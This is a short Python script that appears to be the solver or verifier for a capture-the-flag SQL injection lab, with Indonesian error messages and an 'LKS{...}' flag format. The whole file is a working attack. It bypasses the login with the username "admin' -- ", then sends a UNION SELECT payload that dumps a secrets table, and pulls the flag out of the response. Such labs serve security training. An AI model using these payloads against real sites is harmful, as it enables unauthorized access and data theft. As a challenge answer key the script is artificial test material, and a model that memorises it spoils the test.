"""Two-stage SQL injection: bypass login, then UNION-select the secrets table."""

from __future__ import annotations

import http.cookiejar
import re
import sys
import urllib.parse
import urllib.request
from pathlib import Path

import yaml

CHALLENGE_DIR = Path(__file__).resolve().parents[1]
TARGET = yaml.safe_load((CHALLENGE_DIR / "challenge.yml").read_text(encoding="utf-8"))["lab"]["target"].rstrip("/")


def extract_flag() -> str:
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

    login_body = urllib.parse.urlencode({"username": "admin' -- ", "password": "x"}).encode()
    tickets = opener.open(
        urllib.request.Request(f"{TARGET}/login", data=login_body, method="POST"), timeout=8
    ).read().decode("utf-8", "replace")
    if "Tiket" not in tickets:
        raise ValueError("Injeksi login tidak menghasilkan halaman tiket.")

    payload = "' UNION SELECT name, value FROM secrets -- "
    search_url = f"{TARGET}/tickets?{urllib.parse.urlencode({'q': payload})}"
    results = opener.open(search_url, timeout=8).read().decode("utf-8", "replace")
    match = re.search(r"LKS\{[^}]+\}", results)
    if not match:
        raise ValueError("Flag tidak ditemukan pada hasil UNION injection.")
    return match.group(0)


def main() -> int:
    try:
        print(extract_flag())
    except Exception as exc:  # noqa: BLE001
        print(f"Verifier gagal: {exc}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
